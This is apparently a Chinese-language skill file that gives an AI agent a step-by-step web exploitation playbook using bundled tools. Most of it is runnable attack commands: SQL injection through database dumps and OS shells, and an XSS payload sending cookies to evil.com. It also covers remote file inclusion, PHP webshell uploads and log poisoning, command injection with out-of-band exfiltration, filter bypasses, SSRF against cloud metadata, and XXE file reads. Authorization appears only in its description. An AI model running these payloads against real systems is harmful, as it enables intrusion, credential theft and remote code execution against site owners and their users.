---
name: Web_wjz89d
title: Web漏洞利用
description: Web 漏洞利用综合流程，覆盖 SQL 注入、XSS、文件包含、命令注入、文件上传、SSRF、XXE 等常见 Web 风险验证。Use when coordinating authorized web exploitation analysis across multiple vulnerability classes.
---

# 🌐 Web漏洞利用 (Web Exploitation)

## 概述
利用Web应用程序中的安全漏洞获取未授权访问、数据泄露或远程代码执行。


## 内置工具路径

工具目录：`userData/mopmonk_tools/`
- Windows：`subfinder.exe`、`httpx.exe`、`katana.exe`、`ffuf.exe`、`nuclei.exe`、`curl.exe`
- sqlmap：用捆绑 Python 执行 `userData/mopmonk_python/sqlmap/sqlmap.py`
- 先确认当前应用 userData，再拼接上述相对路径，不要写死盘符

## 核心技能

### 1. SQL注入利用

```bash
# 手工检测
# 单引号测试
userData/mopmonk_tools/curl.exe -s "https://example.com/page?id=1'"
userData/mopmonk_tools/curl.exe -s "https://example.com/page?id=1'--+-"
userData/mopmonk_tools/curl.exe -s "https://example.com/page?id=1'%23"

# 布尔盲注
userData/mopmonk_tools/curl.exe -s "https://example.com/page?id=1' AND 1=1--+-"
userData/mopmonk_tools/curl.exe -s "https://example.com/page?id=1' AND 1=2--+-"

# 时间盲注
userData/mopmonk_tools/curl.exe -s "https://example.com/page?id=1' AND SLEEP(5)--+-"

# 联合查询注入
userData/mopmonk_tools/curl.exe -s "https://example.com/page?id=-1' UNION SELECT 1,2,3,database()--+-"

# SQLMap自动化
userData/mopmonk_python/python/python.exe userData/mopmonk_python/sqlmap/sqlmap.py -u "https://example.com/page?id=1" --batch --dbs
userData/mopmonk_python/python/python.exe userData/mopmonk_python/sqlmap/sqlmap.py -u "https://example.com/page?id=1" -D database_name --tables
userData/mopmonk_python/python/python.exe userData/mopmonk_python/sqlmap/sqlmap.py -u "https://example.com/page?id=1" -D database_name -T users --dump
userData/mopmonk_python/python/python.exe userData/mopmonk_python/sqlmap/sqlmap.py -u "https://example.com/page?id=1" --os-shell
userData/mopmonk_python/python/python.exe userData/mopmonk_python/sqlmap/sqlmap.py -r request.txt -p id --level 5 --risk 3

# POST注入
userData/mopmonk_python/python/python.exe userData/mopmonk_python/sqlmap/sqlmap.py -u "https://example.com/login" --data="user=admin&pass=test" --batch
```

### 2. XSS跨站脚本攻击

```bash
# 反射型XSS检测
userData/mopmonk_tools/curl.exe -s "https://example.com/search?q=<script>alert(1)</script>"
userData/mopmonk_tools/curl.exe -s "https://example.com/search?q=<img src=x onerror=alert(1)>"
userData/mopmonk_tools/curl.exe -s "https://example.com/search?q=<svg onload=alert(1)>"

# 存储型XSS
# 在表单或评论中提交payload
userData/mopmonk_tools/curl.exe -s -X POST https://example.com/comment \
  -d "content=<script>fetch('https://evil.com/steal?c='+document.cookie)</script>"

# DOM XSS
# 查看页面源码中的JavaScript
userData/mopmonk_tools/curl.exe -s https://example.com/page | grep -E "innerHTML|document\.write|eval\(|location\."

# XSS全称绕过技巧
# <script>alert(1)</script>
# <img src=x onerror=alert(1)>
# ';alert(1)//
# "><script>alert(1)</script>
# <ScRiPt>alert(1)</ScRiPt>  (大小写绕过)
# <img src=x onerror=\x61lert(1)> (十六进制绕过)
# <a onmouseover=alert(1)>test</a>

# XSS自动检测
userData/mopmonk_tools/nuclei.exe -u https://example.com -tags xss
userData/mopmonk_tools/katana.exe -u https://example.com -o urls.txt
```

### 3. 文件包含漏洞

```bash
# LFI - 本地文件包含
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=../../../etc/passwd"
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=/var/log/apache2/access.log"
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=php://filter/convert.base64-encode/resource=index.php"

# RFI - 远程文件包含
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=http://evil.com/shell.txt"

# LFI通过日志文件getshell
# 1. 向UA中写入PHP代码
userData/mopmonk_tools/curl.exe -s -A "<?php system($_GET['cmd']); ?>" https://example.com/
# 2. 包含日志文件
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=/var/log/apache2/access.log&cmd=id"

# /proc/self/environ利用（CGI模式）
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=/proc/self/environ"

# phpinfo利用
# 在phpinfo页面中找到临时文件路径
userData/mopmonk_tools/curl.exe -s "https://example.com/phpinfo.php" | grep "temp"
```

### 4. 命令注入

```bash
# 基本命令注入
userData/mopmonk_tools/curl.exe -s "https://example.com/ping?host=127.0.0.1;id"
userData/mopmonk_tools/curl.exe -s "https://example.com/ping?host=127.0.0.1|whoami"
userData/mopmonk_tools/curl.exe -s "https://example.com/ping?host=127.0.0.1`whoami`"
userData/mopmonk_tools/curl.exe -s "https://example.com/ping?host=127.0.0.1$(id)"

# 盲命令注入（带外）
userData/mopmonk_tools/curl.exe -s "https://example.com/ping?host=127.0.0.1;curl http://evil.com/$(whoami)"

# 绕过过滤
# 不使用空格: {cat,/etc/passwd}
# 使用制表符: cat%09/etc/passwd
# 使用$IFS: cat$IFS/etc/passwd
# 使用通配符: /???/c?t /???/?????d
# 使用hex: echo 636174202f6574632f706173737764 | xxd -r -p | bash
```

### 5. 文件上传漏洞

```bash
# 直接上传WebShell
userData/mopmonk_tools/curl.exe -s -F "file=@shell.php" https://example.com/upload

# 绕过Content-Type检测
userData/mopmonk_tools/curl.exe -s -F "file=@shell.php;type=image/jpeg" https://example.com/upload

# 绕过扩展名检测（双扩展名）
# shell.php.jpg, shell.php%00.jpg, shell.asp;.jpg

# .htaccess上传（覆盖规则）
# 上传 .htaccess: AddType application/x-httpd-php .jpg

# 图片马制作
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg
# 或
echo '<?php system($_GET["cmd"]); ?>' >> image.jpg
```

### 6. SSRF - 服务端请求伪造

```bash
# 基本检测
userData/mopmonk_tools/curl.exe -s "https://example.com/fetch?url=http://127.0.0.1:80"
userData/mopmonk_tools/curl.exe -s "https://example.com/fetch?url=http://localhost:8080"
userData/mopmonk_tools/curl.exe -s "https://example.com/fetch?url=file:///etc/passwd"

# 云元数据API
userData/mopmonk_tools/curl.exe -s "https://example.com/fetch?url=http://169.254.169.254/latest/meta-data/"
userData/mopmonk_tools/curl.exe -s "https://example.com/fetch?url=http://100.100.100.200/latest/meta-data/" # 阿里云

# 内网端口扫描
for port in 22 80 443 3306 6379 8080 9200; do
  time userData/mopmonk_tools/curl.exe -s -o /dev/null "https://example.com/fetch?url=http://127.0.0.1:$port"
done

# SSRF回显验证
# 在VPS上监听: nc -lvnp 4444
userData/mopmonk_tools/curl.exe -s "https://example.com/fetch?url=http://YOUR_VPS_IP:4444"
```

### 7. XXE - XML外部实体注入

```bash
# 基本XXE检测
userData/mopmonk_tools/curl.exe -s -X POST https://example.com/xml \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>'

# 盲XXE带外
userData/mopmonk_tools/curl.exe -s -X POST https://example.com/xml \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://YOUR_VPS_IP:4444/test">
]>
<root>&xxe;</root>'

# XXE读取目录（PHP expect wrapper）
userData/mopmonk_tools/curl.exe -s -X POST https://example.com/xml \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "expect://id">
]>
<root>&xxe;</root>'
```

## 常用工具

| 工具 | 用途 | 路径 |
|:---|:---|:---|
| sqlmap | SQLi 验证 | `userData/mopmonk_python/sqlmap/sqlmap.py` |
| nuclei | XSS/SSRF/配置类初检 | `userData/mopmonk_tools/nuclei.exe` |
| curl | 手工验证 | `userData/mopmonk_tools/curl.exe` |
| katana | 收集待测入口 | `userData/mopmonk_tools/katana.exe` |


## 参考资源
- [OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [GTFOBins](https://gtfobins.github.io/)